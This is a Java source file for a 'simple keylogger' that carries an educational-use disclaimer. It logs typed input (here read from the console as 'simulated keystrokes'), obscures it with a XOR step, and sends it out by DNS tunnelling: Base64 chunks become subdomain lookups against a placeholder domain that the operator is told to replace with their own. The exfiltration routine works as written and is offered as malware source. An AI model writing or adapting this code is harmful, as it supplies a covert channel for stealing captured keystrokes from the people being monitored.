import java.io.File;
import java.io.FileWriter;
import java.io.IOException;
import java.util.Date;
import java.util.Scanner;
import java.util.Base64;
import java.net.InetAddress;
import java.net.UnknownHostException;

// Disclaimer: This code is for educational purposes only.
// Unauthorized access or damage to computer systems is illegal and unethical.

public class SimpleKeylogger {

    private static String LOG_FILE = "keystrokes.log"; // Default log file
    private static final String DNS_TUNNEL_DOMAIN = "your_domain_here.com"; // Replace with your domain

    public static void main(String[] args) {
        // Parse command-line arguments
        for (int i = 0; i < args.length; i++) {
            if (args[i].equals("--log-file") && i + 1 < args.length) {
                LOG_FILE = args[i + 1];
                i++; // Skip next argument as it's the value for --log-file
            } else if (args[i].equals("--help")) {
                System.out.println("Usage: java SimpleKeylogger [--log-file <path>]");
                System.out.println("  --log-file <path> : Specify the path for the log file (default: keystrokes.log)");
                System.out.println("  --help            : Display this help message.");
                return;
            }
        }

        System.out.println("[*] Simple Java Keylogger started. Logging to " + LOG_FILE);
        System.out.println("[*] Press Ctrl+C to stop.");

        try {
            FileWriter writer = new FileWriter(LOG_FILE, true);
            Scanner scanner = new Scanner(System.in);
            System.out.println("[*] Enter simulated keystrokes (type 'exit' to stop): ");
            while (scanner.hasNextLine()) {
                String input = scanner.nextLine();
                if (input.equalsIgnoreCase("exit")) {
                    break;
                }
                String obfuscatedInput = obfuscateKeystrokes(input);
                String logEntry = String.format("[%s] Simulated keystroke: %s\n", new Date(), obfuscatedInput);
                writer.write(logEntry);
                writer.flush();
                sendDataViaDNSTunnel(obfuscatedInput);
            }
            scanner.close();
        } catch (IOException e) {
            System.err.println("Error: " + e.getMessage());
        }
    }

    private static String obfuscateKeystrokes(String input) {
        // Simple XOR obfuscation for demonstration
        StringBuilder obfuscated = new StringBuilder();
        for (char c : input.toCharArray()) {
            obfuscated.append((char) (c ^ 0x55)); // XOR with a random byte
        }
        return obfuscated.toString();
    }

    private static void sendDataViaDNSTunnel(String data) {
        String encoded = Base64.getEncoder().encodeToString(data.getBytes());
        // Split the encoded string into smaller chunks if it's too long for a single DNS query
        int chunkSize = 63; // Max length for a DNS label
        for (int i = 0; i < encoded.length(); i += chunkSize) {
            String chunk = encoded.substring(i, Math.min(encoded.length(), i + chunkSize));
            String fullDomain = chunk + "." + DNS_TUNNEL_DOMAIN;
            new Thread(() -> {
                try {
                    InetAddress.getByName(fullDomain);
                    // System.out.println("[*] Sent DNS query for: " + fullDomain); // For debugging
                } catch (UnknownHostException e) {
                    // Expected exception, as the domain won't actually resolve
                    // System.err.println("DNS Tunneling Error: " + e.getMessage()); // For debugging
                }
            }).start();
            try {
                Thread.sleep(100); // Small delay to avoid overwhelming DNS resolver
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }
    }
}